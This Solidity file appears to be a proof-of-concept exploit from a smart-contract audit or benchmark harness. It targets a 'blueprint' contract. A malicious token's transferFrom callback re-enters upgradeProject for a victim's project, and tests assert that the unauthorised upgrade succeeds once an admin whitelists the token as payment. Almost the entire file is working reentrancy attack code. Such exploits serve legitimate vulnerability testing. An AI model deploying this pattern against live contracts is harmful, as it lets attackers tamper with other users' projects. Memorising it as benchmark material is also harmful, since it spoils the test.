// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IUpgradeProject_579_L08_r1 {
    function upgradeProject(bytes32 projectId) external;
}

contract MaliciousReentrantToken_579_L08_r1 {
    address public immutable blueprint;
    bytes32 public immutable victimProjectId;
    bool public attempted;
    bool public upgradeSucceeded;

    constructor(address _blueprint, bytes32 _victimProjectId) {
        blueprint = _blueprint;
        victimProjectId = _victimProjectId;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        attempted = true;
        try IUpgradeProject_579_L08_r1(blueprint).upgradeProject(victimProjectId) {
            upgradeSucceeded = true;
        } catch {}
        return true;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 0;
    }

    function allowance(address, address) external pure returns (uint256) {
        return 0;
    }

    function totalSupply() external pure returns (uint256) {
        return 0;
    }
}

contract Exploit_579_L08_r1 is ExhibitHarness {
    function _createVictimProject(address victim, bytes32 victimProjectId) internal {
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(
            victimProjectId,
            "victimBase64Proposal",
            "https://victim.example"
        );
    }

    function _enableMaliciousPayment(address token) internal {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, 100e18);
    }

    function _attackerCreateAgent(address attacker, address token, bytes32 attackerProjectId) internal {
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            attackerProjectId,
            "attackerBase64Proposal",
            address(0),
            "https://attacker.example",
            token
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        bytes32 victimProjectId = bytes32(uint256(0x1111));
        bytes32 attackerProjectId = bytes32(uint256(0x2222));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _createVictimProject(victim, victimProjectId);

        MaliciousReentrantToken_579_L08_r1 token = new MaliciousReentrantToken_579_L08_r1(address(blueprint), victimProjectId);
        _attacker(address(token));
        _measureToken(address(token));

        _enableMaliciousPayment(address(token));

        _attackerCreateAgent(attacker, address(token), attackerProjectId);

        assertTrue(token.attempted(), "malicious transferFrom callback not reached");
        assertTrue(token.upgradeSucceeded(), "reentrant upgradeProject did not succeed");
    }
}
